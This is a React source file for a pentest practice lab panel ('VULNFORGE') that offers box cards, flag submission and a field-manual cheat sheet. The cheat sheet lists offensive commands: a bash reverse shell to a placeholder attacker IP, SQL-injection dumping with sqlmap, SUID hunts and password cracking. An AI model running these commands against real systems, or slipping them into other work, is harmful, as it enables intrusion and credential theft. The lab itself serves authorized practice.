import React, { useCallback, useEffect, useMemo, useRef, useState } from "react";
import { renderMarkdown } from "./md.js";

const api = {
  async boxes() { return (await fetch("/api/boxes")).json(); },
  async act(id, a, body) {
    return (await fetch(`/api/box/${id}/${a}`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: body ? JSON.stringify(body) : undefined,
    })).json();
  },
  async content(file) {
    const r = await fetch(`/api/content?file=${encodeURIComponent(file)}`);
    if (!r.ok) return null;
    return (await r.json()).text;
  },
  async notes() { return (await fetch("/api/notes")).json(); },
  async saveNote(id, text) {
    return fetch("/api/notes", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ id, text }) });
  },
  async progress() { return (await fetch("/api/progress")).json(); },
  async saveProgress(id, done) {
    return fetch("/api/progress", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ id, done }) });
  },
  async me() { return (await fetch("/api/me")).json(); },
  async login(username, password) {
    const r = await fetch("/api/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ username, password }) });
    return { ok: r.ok, ...(await r.json()) };
  },
  async setup(username, password) {
    const r = await fetch("/api/setup", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ username, password }) });
    return { ok: r.ok, ...(await r.json()) };
  },
  async logout() { return fetch("/api/logout", { method: "POST" }); },
};

const DIFF = {
  easy: { label: "EASY", cls: "text-easyc border-easyc/40" },
  medium: { label: "MEDIUM", cls: "text-medc border-medc/40" },
  hard: { label: "HARD", cls: "text-hardc border-hardc/40" },
};

function useClipboard() {
  const [hit, setHit] = useState("");
  const copy = (txt, key) => { navigator.clipboard?.writeText(txt); setHit(key); setTimeout(() => setHit(""), 900); };
  return { hit, copy };
}

function Markdown({ text }) {
  return <div className="prose-md" dangerouslySetInnerHTML={{ __html: renderMarkdown(text || "") }} />;
}

// The address you reached the panel on is also the address the boxes are
// published on (same host), so we can target it directly.
const HOST = typeof window !== "undefined" ? window.location.hostname : "TARGET";

// Rewrite a toolkit command (written against the box's own IP/ports) to the
// published host and its remapped ports.
function fillCmd(cmd, host, ports) {
  if (!ports?.length) return cmd.replaceAll("TARGET", host);
  const web = ports.find((p) => /^http/.test(p.name));
  const ssh = ports.find((p) => p.name === "ssh");
  let out = cmd;
  for (const p of ports) out = out.replaceAll(`TARGET:${p.container}`, `${host}:${p.host}`);     // explicit ports
  if (web) out = out.replace(/(https?:\/\/)TARGET(?!:)/g, `$1${host}:${web.host}`);              // implicit :80 web
  if (ssh && /\bssh\b/.test(out) && !/\s-p\s/.test(out)) out = out.replace(/\bssh\s+/, `ssh -p ${ssh.host} `);
  return out.replaceAll("TARGET", host);
}

function Collapse({ title, children, tone = "ghost", defaultOpen = false }) {
  const [open, setOpen] = useState(defaultOpen);
  const toneCls = tone === "warn" ? "text-warn" : tone === "danger" ? "text-danger" : "text-neon/90";
  return (
    <div className="border border-edge rounded-lg overflow-hidden">
      <button onClick={() => setOpen((o) => !o)} className={`w-full text-left px-3 py-2 text-sm font-semibold flex justify-between items-center bg-panel2 ${toneCls}`}>
        <span>{title}</span><span className="text-muted">{open ? "−" : "+"}</span>
      </button>
      {open && <div className="px-3 py-2 text-sm bg-panel/60">{children}</div>}
    </div>
  );
}

function FlagBox({ box, onSolved }) {
  const [val, setVal] = useState("");
  const [msg, setMsg] = useState(null);
  const submit = async () => {
    const r = await api.act(box.id, "submit", { flag: val });
    if (r.ok) { setMsg({ good: true, text: `${r.kind.toUpperCase()} flag accepted — +${r.points} pts${r.first ? "" : " (already owned)"}` }); setVal(""); onSolved(); }
    else setMsg({ good: false, text: r.reason || "Rejected" });
    setTimeout(() => setMsg(null), 4000);
  };
  return (
    <div>
      <div className="flex gap-2">
        <input value={val} onChange={(e) => setVal(e.target.value)} onKeyDown={(e) => e.key === "Enter" && submit()}
          placeholder="VF{...}" className="flex-1 field" />
        <button className="btn btn-neon" onClick={submit} disabled={!val}>[ submit ]</button>
      </div>
      {msg && <div className={`mt-1 text-xs ${msg.good ? "text-neon" : "text-danger"}`}>{msg.text}</div>}
    </div>
  );
}

function Notes({ id }) {
  const [text, setText] = useState("");
  const [saved, setSaved] = useState(true);
  const t = useRef(null);
  useEffect(() => { api.notes().then((n) => setText(n[id] || "")); }, [id]);
  const onChange = (e) => {
    setText(e.target.value); setSaved(false);
    clearTimeout(t.current);
    t.current = setTimeout(() => { api.saveNote(id, e.target.value).then(() => setSaved(true)); }, 600);
  };
  return (
    <div>
      <textarea value={text} onChange={onChange} rows={5} placeholder="// recon notes, creds, open ports, ideas…"
        className="w-full field resize-y" />
      <div className="text-[11px] text-muted mt-1">{saved ? "● saved to disk" : "○ saving…"}</div>
    </div>
  );
}

function BoxCard({ box, refresh }) {
  const [guide, setGuide] = useState(null);
  const [busy, setBusy] = useState(false);
  const { hit, copy } = useClipboard();
  const running = box.status?.running;
  const solved = box.solved || {};
  const diff = DIFF[box.difficulty];

  useEffect(() => { api.content(`boxes/${box.id}.json`).then((t) => t && setGuide(JSON.parse(t))); }, [box.id]);

  const act = async (a) => { setBusy(true); await api.act(box.id, a); await refresh(); setBusy(false); };

  return (
    <div className="card p-4 flex flex-col gap-3">
      <div className="flex items-start justify-between gap-2">
        <div>
          <div className="flex items-center gap-2">
            <h3 className="display text-2xl text-neon glow leading-none">{box.name}</h3>
            <span className={`tag ${diff.cls}`}>{diff.label}</span>
          </div>
          <p className="text-sm text-muted mt-0.5">{box.tagline}</p>
        </div>
        <div className="text-right text-xs shrink-0 space-y-0.5">
          <div className={solved.user ? "text-neon glow" : "text-muted"}>[{solved.user ? "✓" : " "}] user</div>
          <div className={solved.root ? "text-neon glow" : "text-muted"}>[{solved.root ? "✓" : " "}] root</div>
        </div>
      </div>

      <div className="flex flex-wrap gap-1">{box.tags.map((t) => <span key={t} className="tag">{t}</span>)}</div>

      <div className="flex items-center gap-2 text-sm">
        <span className={`h-2 w-2 ${running ? "bg-neon animate-pulse shadow-glow" : "bg-edge"}`} />
        {running ? (
          <>
            <span className="text-muted">TARGET</span>
            <button className="text-neon font-bold glow" title="copy host" onClick={() => copy(HOST, "host")}>{HOST}</button>
            {hit === "host" && <span className="text-[11px] text-warn animate-blink">copied</span>}
            <span className="text-edge">│</span>
            <span className="text-muted">{(box.status.ports || []).map((s) => `${s.name}:${s.host}`).join("  ")}</span>
          </>
        ) : <span className="text-muted">● offline</span>}
      </div>

      <div className="flex gap-2 flex-wrap">
        {!running
          ? <button className="btn btn-neon" disabled={busy} onClick={() => act("spawn")}>{busy ? "booting…" : "[ spawn ]"}</button>
          : <button className="btn btn-danger" disabled={busy} onClick={() => act("stop")}>{busy ? "…" : "[ stop ]"}</button>}
        {running && (box.status.ports?.length > 0) && (
          <button className="btn btn-ghost"
            onClick={() => copy(`nmap -sT -sVC -p ${box.status.ports.map((p) => p.host).join(",")} ${HOST}`, "nmap")}>
            {hit === "nmap" ? "✓ copied" : "copy nmap"}
          </button>
        )}
        {running && box.status.webHostPort && (
          <a className="btn btn-ghost" href={`http://${HOST}:${box.status.webHostPort}`} target="_blank" rel="noreferrer"
            title="Open this box's website in your browser">open web ↗</a>
        )}
      </div>

      <p className="text-sm text-fg">{box.summary}</p>

      {running && (
        <div>
          <div className="text-xs text-muted mb-1">Submit a flag you captured</div>
          <FlagBox box={box} onSolved={refresh} />
        </div>
      )}

      <div className="flex flex-col gap-2">
        <Collapse title="① Where to start">
          <p className="text-fg">{box.firstStep}</p>
        </Collapse>

        {guide?.tools && (
          <Collapse title="② Toolkit — tools & how to use them">
            <p className="text-xs text-muted mb-2">{running
              ? <>Commands are filled in for <span className="text-neon">{HOST}</span> with this box's published ports. Run them from your Kali box.</>
              : <>Spawn the box to auto-fill the target. <span className="text-warn">TARGET</span> = the panel's host, on the port shown per service.</>}</p>
            <div className="space-y-2.5">
              {guide.tools.map((t, i) => {
                const cmd = running ? fillCmd(t.cmd, HOST, box.status.ports) : t.cmd;
                return (
                  <div key={i}>
                    <div className="text-xs"><span className="text-neon font-bold">{t.name}</span> <span className="text-muted">— {t.use}</span></div>
                    <div className="flex gap-2 items-start mt-1">
                      <code className="flex-1 bg-black/40 border border-edge px-2 py-1 text-[12px] text-cyan overflow-x-auto whitespace-pre">{cmd}</code>
                      <button className="btn btn-ghost text-[10px] shrink-0" onClick={() => copy(cmd, `tool${i}`)}>{hit === `tool${i}` ? "✓" : "copy"}</button>
                    </div>
                  </div>
                );
              })}
            </div>
          </Collapse>
        )}

        {guide?.objectives && (
          <Collapse title="What you'll learn">
            <ul className="list-disc ml-4 space-y-1 text-fg">{guide.objectives.map((o, i) => <li key={i}>{o}</li>)}</ul>
            {guide.concepts && <div className="mt-2 space-y-1">{guide.concepts.map((c, i) => (
              <div key={i} className="text-xs"><span className="text-neon">{c.term}</span> — <span className="text-muted">{c.explain}</span></div>
            ))}</div>}
          </Collapse>
        )}

        {guide?.hints && (
          <Collapse title={`Hints (${guide.hints.length}) — reveal only what you need`} tone="warn">
            <div className="space-y-2">{guide.hints.map((h, i) => (
              <Collapse key={i} title={`Hint ${i + 1}: ${h.title}`} tone="warn">
                <Markdown text={h.text} />
              </Collapse>
            ))}</div>
          </Collapse>
        )}

        {guide?.walkthrough && (
          <Collapse title="Full walkthrough (spoilers)" tone="danger">
            <p className="text-xs text-danger mb-2">Try the hints first. Reading this gives away the whole box.</p>
            <div className="space-y-2">{guide.walkthrough.map((s, i) => (
              <Collapse key={i} title={`Step ${i + 1}: ${s.title}`} tone="danger">
                <Markdown text={s.body} />
              </Collapse>
            ))}</div>
          </Collapse>
        )}

        <Collapse title="Notebook">
          <Notes id={box.id} />
        </Collapse>
      </div>
    </div>
  );
}

function Dashboard({ data, refresh }) {
  const boxes = data?.boxes || [];
  const totals = useMemo(() => {
    let pts = 0, max = 0, owned = 0;
    for (const b of boxes) {
      max += b.userPoints + b.rootPoints;
      if (b.solved?.user) pts += b.userPoints;
      if (b.solved?.root) pts += b.rootPoints;
      if (b.solved?.root) owned += 1;
    }
    return { pts, max, owned, count: boxes.length };
  }, [boxes]);
  const groups = ["easy", "medium", "hard"];
  const SEG = 28;
  const filled = totals.max ? Math.round((totals.pts / totals.max) * SEG) : 0;
  const bar = "█".repeat(filled) + "░".repeat(SEG - filled);
  return (
    <div className="space-y-6">
      <div className="card p-4 flex flex-wrap gap-8 items-center">
        <div><div className="display text-5xl text-neon glow leading-none">{String(totals.pts).padStart(3, "0")}</div><div className="text-[11px] text-muted uppercase tracking-widest mt-1">points / {totals.max}</div></div>
        <div><div className="display text-5xl text-warn leading-none">{totals.owned}/{totals.count}</div><div className="text-[11px] text-muted uppercase tracking-widest mt-1">boxes rooted</div></div>
        <div className="flex-1 min-w-[260px]">
          <div className="text-neon glow text-sm tracking-[0.15em] overflow-hidden whitespace-nowrap">[{bar}]</div>
          <div className="text-xs text-muted mt-2">lab subnet <span className="text-cyan">{data?.subnet || "10.13.37.0/24"}</span> <span className="text-edge">::</span> attack from your kali box</div>
        </div>
      </div>
      {groups.map((g) => (
        <div key={g}>
          <h2 className={`display text-xl mb-3 ${DIFF[g].cls}`}>
            <span className="text-edge">//</span> {DIFF[g].label} <span className="text-edge text-sm">[{boxes.filter((b) => b.difficulty === g).length}]</span>
          </h2>
          <div className="grid gap-6 md:grid-cols-2">
            {boxes.filter((b) => b.difficulty === g).map((b) => <BoxCard key={b.id} box={b} refresh={refresh} />)}
          </div>
        </div>
      ))}
    </div>
  );
}

function LearningPath() {
  const [path, setPath] = useState(null);
  const [active, setActive] = useState(null);
  const [body, setBody] = useState("");
  const [done, setDone] = useState({});
  useEffect(() => { api.content("learning-path.json").then((t) => t && setPath(JSON.parse(t))); }, []);
  useEffect(() => { api.progress().then((p) => setDone(p || {})); }, []);
  const open = async (lesson) => { setActive(lesson); setBody(await api.content(`lessons/${lesson.file}`) || "_Lesson not found._"); };
  const toggle = (id) => {
    const next = !done[id];
    setDone((d) => ({ ...d, [id]: next }));
    api.saveProgress(id, next);
  };
  if (!path) return <div className="text-muted">Loading curriculum…</div>;
  const allLessons = path.modules.flatMap((m) => m.lessons);
  const total = allLessons.length;
  const completed = allLessons.filter((l) => done[l.id]).length;
  return (
    <div className="grid gap-6 md:grid-cols-[340px_1fr]">
      <div className="space-y-4">
        <p className="text-sm text-muted">{path.intro}</p>
        <div className="text-xs text-muted">
          Progress <span className="text-neon glow">{completed}</span> / {total} lessons complete
        </div>
        {path.modules.map((m) => {
          const mDone = m.lessons.filter((l) => done[l.id]).length;
          return (
            <div key={m.id} className="card p-3">
              <div className="flex items-center justify-between gap-2">
                <div className="font-bold text-neon">{m.title}</div>
                <span className={`text-[11px] shrink-0 ${mDone === m.lessons.length ? "text-neon glow" : "text-muted"}`}>{mDone}/{m.lessons.length}</span>
              </div>
              <div className="text-xs text-muted mb-2">{m.summary}</div>
              <ul className="space-y-1.5">
                {m.lessons.map((l) => (
                  <li key={l.id} className="flex items-start gap-2">
                    <label className="shrink-0 mt-0.5 cursor-pointer select-none" title="Mark this lesson complete">
                      <input type="checkbox" className="sr-only peer" checked={!!done[l.id]} onChange={() => toggle(l.id)} />
                      <span className="inline-flex h-4 w-4 items-center justify-center border border-edge text-[11px] leading-none text-neon peer-checked:bg-neon/20 peer-checked:border-neon2 peer-focus:border-neon2">
                        {done[l.id] ? "✓" : ""}
                      </span>
                    </label>
                    <button onClick={() => open(l)} className={`text-sm text-left hover:text-neon ${active?.id === l.id ? "text-neon" : "text-muted"}`}>
                      › {l.title}{l.box && <span className="tag ml-1">{l.box}</span>}
                    </button>
                  </li>
                ))}
              </ul>
            </div>
          );
        })}
      </div>
      <div className="card p-5 min-h-[300px]">
        {active ? (
          <>
            <Markdown text={body} />
            <div className="mt-6 pt-4 border-t border-edge">
              <label className="inline-flex items-center gap-2 cursor-pointer select-none">
                <input type="checkbox" className="sr-only peer" checked={!!done[active.id]} onChange={() => toggle(active.id)} />
                <span className="inline-flex h-5 w-5 items-center justify-center border border-edge text-xs text-neon peer-checked:bg-neon/20 peer-checked:border-neon2">
                  {done[active.id] ? "✓" : ""}
                </span>
                <span className={`text-sm ${done[active.id] ? "text-neon glow" : "text-muted"}`}>
                  {done[active.id] ? "Learning complete" : "Mark learning complete"}
                </span>
              </label>
            </div>
          </>
        ) : <div className="text-muted">Select a lesson to begin. The path runs top to bottom — each module ends with a box that uses the skill you just learned. Tick a lesson off as you finish it; your progress is saved.</div>}
      </div>
    </div>
  );
}

function ToolsSkills() {
  const [data, setData] = useState(null);
  const { hit, copy } = useClipboard();
  useEffect(() => { api.content("tools-skills.json").then((t) => t && setData(JSON.parse(t))); }, []);
  if (!data) return <div className="text-muted">Loading…</div>;
  const Cmd = ({ cmd, k }) => (
    <div className="flex gap-2 items-start mt-1">
      <code className="flex-1 bg-black/40 border border-edge px-2 py-1 text-[12px] text-cyan overflow-x-auto whitespace-pre">{cmd}</code>
      <button className="btn btn-ghost text-[10px] shrink-0" onClick={() => copy(cmd, k)}>{hit === k ? "✓" : "copy"}</button>
    </div>
  );
  return (
    <div className="space-y-6">
      <div className="card p-5">
        <h1 className="display text-2xl text-neon glow mb-2">// The attack loop</h1>
        <p className="text-sm text-fg leading-relaxed">{data.intro}</p>
      </div>
      {data.phases.map((ph) => (
        <div key={ph.id} className="card p-5">
          <h2 className="display text-xl text-magenta mb-1">
            <span className="text-edge">{ph.num} ·</span> {ph.title}
          </h2>
          <p className="text-sm text-muted mb-3">{ph.goal}</p>

          <h3 className="text-xs font-bold text-warn uppercase tracking-wide mb-1">The steps</h3>
          <ol className="list-decimal ml-5 space-y-1 text-sm text-fg mb-4">
            {ph.steps.map((s, i) => <li key={i}>{s}</li>)}
          </ol>

          <h3 className="text-xs font-bold text-warn uppercase tracking-wide mb-2">The tools</h3>
          <div className="space-y-4">
            {ph.tools.map((t, i) => (
              <div key={i} className="border border-edge rounded-lg p-3 bg-panel/60">
                <div className="text-sm"><span className="text-neon font-bold">{t.name}</span></div>
                <p className="text-xs text-muted mt-0.5 mb-2">{t.what}</p>
                <div className="text-[11px] text-neon/80 uppercase tracking-wider">Basic</div>
                <Cmd cmd={t.basic} k={`${ph.id}${i}b`} />
                {t.basicNote && <p className="text-[11px] text-muted mt-1">{t.basicNote}</p>}
                <div className="text-[11px] text-neon/80 uppercase tracking-wider mt-3">Intermediate</div>
                <Cmd cmd={t.inter} k={`${ph.id}${i}i`} />
                {t.interNote && <p className="text-[11px] text-muted mt-1">{t.interNote}</p>}
              </div>
            ))}
          </div>
        </div>
      ))}
      <div className="card p-5">
        <p className="text-sm text-warn/90 italic">{data.closing}</p>
      </div>
    </div>
  );
}

const CHEATS = (subnet) => [
  { group: "Recon", items: [
    ["Ping sweep the lab", `nmap -sn ${subnet}`],
    ["Fast all-ports TCP scan (use -sT in WSL)", "nmap -sT -p- --min-rate 2000 TARGET"],
    ["Service + script scan on found ports", "nmap -sT -sVC -p22,80 TARGET"],
    ["Directory brute force", "gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt"],
    ["Virtual host / fuzzing", "ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt"],
    ["Fingerprint the web app", "whatweb http://TARGET"],
  ]},
  { group: "Web", items: [
    ["View response headers", "curl -sI http://TARGET/"],
    ["Check robots / hidden paths", "curl -s http://TARGET/robots.txt"],
    ["SQLi quick test (URL param)", "curl -s 'http://TARGET/search?q=%27'"],
    ["Automate SQLi", "sqlmap -u 'http://TARGET/search?q=1' --batch --dump"],
    ["Decode a JWT", "echo TOKEN | cut -d. -f2 | base64 -d 2>/dev/null"],
  ]},
  { group: "Access & shells", items: [
    ["SSH with password", "ssh user@TARGET"],
    ["Reverse shell listener (on Kali)", "nc -lvnp 4444"],
    ["Bash reverse shell (on target)", "bash -i >& /dev/tcp/YOUR_KALI_IP/4444 0>&1"],
    ["Your Kali IP in the lab", "ip -4 addr show eth0 | grep inet"],
    ["Upgrade to a pty", "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"],
  ]},
  { group: "Privilege escalation", items: [
    ["What can I sudo?", "sudo -l"],
    ["Find SUID binaries", "find / -perm -4000 -type f 2>/dev/null"],
    ["Find capabilities", "getcap -r / 2>/dev/null"],
    ["World-writable files", "find / -writable -type f 2>/dev/null | grep -v proc"],
    ["Cron jobs", "cat /etc/crontab; ls -la /etc/cron.d"],
    ["Crack an SSH key passphrase", "ssh2john key > key.hash && john --wordlist=/usr/share/wordlists/rockyou.txt key.hash"],
    ["Crack MD5 hashes", "hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt"],
    ["GTFOBins reference", "https://gtfobins.github.io/"],
  ]},
];

function FieldManual({ subnet }) {
  const { hit, copy } = useClipboard();
  const groups = CHEATS(subnet || "10.13.37.0/24");
  return (
    <div className="space-y-6">
      <p className="text-sm text-muted">Replace <span className="text-neon">TARGET</span> with the lab host — <span className="text-neon">{HOST}</span> — and use the <span className="text-neon">per-service port shown on each box card</span> (e.g. ssh is on 221x, web on 801x), since the boxes are published on the host's ports. Replace <span className="text-neon">YOUR_KALI_IP</span> with your attack machine's address. Over WSL use <span className="text-neon">nmap -sT</span>. The box card's <span className="text-neon">copy nmap</span> button fills in the exact ports for you.</p>
      {groups.map((g) => (
        <div key={g.group} className="card p-4">
          <h2 className="font-bold text-neon mb-2">{g.group}</h2>
          <div className="space-y-1">
            {g.items.map(([label, cmd], i) => (
              <div key={i} className="flex items-center gap-3 group">
                <div className="w-56 shrink-0 text-xs text-muted">{label}</div>
                <code className="flex-1 bg-black/40 border border-edge rounded px-2 py-1 text-[13px] text-neon/90 overflow-x-auto">{cmd}</code>
                <button className="btn btn-ghost text-xs" onClick={() => copy(cmd, `${g.group}${i}`)}>{hit === `${g.group}${i}` ? "✓" : "copy"}</button>
              </div>
            ))}
          </div>
        </div>
      ))}
    </div>
  );
}

function Setup() {
  const [txt, setTxt] = useState("");
  useEffect(() => { api.content("setup.md").then((t) => setTxt(t || "")); }, []);
  return <div className="card p-6 max-w-3xl mx-auto"><Markdown text={txt} /></div>;
}

function Panel({ user, onLogout }) {
  const [data, setData] = useState(null);
  const [tab, setTab] = useState("dash");
  const refresh = useCallback(async () => {
    const d = await api.boxes();
    if (d && d.error === "authentication required") { onLogout(); return; }
    setData(d);
  }, [onLogout]);
  useEffect(() => { refresh(); const t = setInterval(refresh, 5000); return () => clearInterval(t); }, [refresh]);

  const online = (data?.boxes || []).filter((b) => b.status?.running).length;
  const tabs = [["dash", "Dashboard"], ["tools", "Tools & Skills"], ["path", "Learning Path"], ["manual", "Field Manual"], ["setup", "Setup & Safety"]];
  return (
    <div className="min-h-screen">
      <header className="border-b-2 border-edge bg-panel/80 backdrop-blur sticky top-0 z-20" style={{ boxShadow: "0 2px 24px rgba(138,123,255,0.14)" }}>
        <div className="max-w-[1500px] mx-auto px-4 py-3 flex items-end gap-4 flex-wrap">
          <div>
            <div className="display text-4xl md:text-5xl brand leading-none cursor-blink">VULNFORGE</div>
            <div className="text-[11px] text-muted uppercase tracking-[0.3em] mt-1">pentest practice terminal</div>
          </div>
          <div className="hidden md:block text-[11px] text-muted leading-tight ml-2 mb-1">
            <div><span className="text-neon">●</span> system online</div>
            <div className="text-edge">v1.0 // {online} boxes live</div>
          </div>
          <nav className="flex gap-1 ml-auto mb-1 flex-wrap items-center">
            {tabs.map(([k, label]) => (
              <button key={k} onClick={() => setTab(k)} className={`btn ${tab === k ? "btn-neon" : "btn-ghost"}`}>{label}</button>
            ))}
            <span className="text-edge mx-1 hidden sm:inline">│</span>
            <span className="text-[11px] text-muted hidden sm:inline" title="signed-in operator">◆ {user}</span>
            <button onClick={onLogout} className="btn btn-ghost" title="Sign out">log out</button>
          </nav>
        </div>
      </header>
      <main className="max-w-[1500px] mx-auto px-4 py-6">
        {tab === "dash" && <Dashboard data={data} refresh={refresh} />}
        {tab === "tools" && <ToolsSkills />}
        {tab === "path" && <LearningPath />}
        {tab === "manual" && <FieldManual subnet={data?.subnet} />}
        {tab === "setup" && <Setup />}
      </main>
      <footer className="max-w-[1500px] mx-auto px-4 py-6 text-[11px] text-muted uppercase tracking-wider border-t border-edge mt-6">
        <span className="text-warn">!</span> authorized self-practice only <span className="text-edge">::</span> attack only boxes in <span className="text-cyan">{data?.subnet || "the lab subnet"}</span>
      </footer>
    </div>
  );
}

function AuthScreen({ mode, onAuthed }) {
  const setup = mode === "setup";
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [confirm, setConfirm] = useState("");
  const [err, setErr] = useState("");
  const [busy, setBusy] = useState(false);

  const submit = async (e) => {
    e?.preventDefault();
    setErr("");
    if (setup && password !== confirm) { setErr("Passwords do not match."); return; }
    if (setup && password.length < 8) { setErr("Password must be at least 8 characters."); return; }
    setBusy(true);
    const r = setup ? await api.setup(username, password) : await api.login(username, password);
    setBusy(false);
    if (r.ok && r.user) onAuthed();
    else setErr(r.error || "Something went wrong.");
  };

  return (
    <div className="min-h-screen flex items-center justify-center px-4">
      <form onSubmit={submit} className="card p-6 w-full max-w-sm space-y-4">
        <div className="text-center">
          <div className="display text-4xl brand leading-none">VULNFORGE</div>
          <div className="text-[11px] text-muted uppercase tracking-[0.3em] mt-1">
            {setup ? "create the first operator" : "operator sign-in"}
          </div>
        </div>
        {setup && <p className="text-xs text-muted">No account exists yet. Choose a username and a password (at least 8 characters). Passwords are stored salted and scrypt-hashed — never in plaintext.</p>}
        <div className="space-y-2">
          <input className="field w-full" placeholder="username" autoComplete="username" value={username}
            onChange={(e) => setUsername(e.target.value)} autoFocus />
          <input className="field w-full" type="password" placeholder="password"
            autoComplete={setup ? "new-password" : "current-password"} value={password}
            onChange={(e) => setPassword(e.target.value)} />
          {setup && <input className="field w-full" type="password" placeholder="confirm password"
            autoComplete="new-password" value={confirm} onChange={(e) => setConfirm(e.target.value)} />}
        </div>
        {err && <div className="text-xs text-danger">{err}</div>}
        <button className="btn btn-neon w-full" type="submit" disabled={busy || !username || !password}>
          {busy ? "…" : setup ? "[ create account ]" : "[ sign in ]"}
        </button>
      </form>
    </div>
  );
}

export default function App() {
  const [auth, setAuth] = useState(undefined); // undefined = still checking
  const check = useCallback(async () => {
    try { setAuth(await api.me()); } catch { setAuth({ user: null, needsSetup: false }); }
  }, []);
  useEffect(() => { check(); }, [check]);
  const logout = useCallback(async () => { await api.logout(); check(); }, [check]);

  if (auth === undefined) return <div className="min-h-screen flex items-center justify-center text-muted">Loading…</div>;
  if (auth.needsSetup) return <AuthScreen mode="setup" onAuthed={check} />;
  if (!auth.user) return <AuthScreen mode="login" onAuthed={check} />;
  return <Panel user={auth.user} onLogout={logout} />;
}
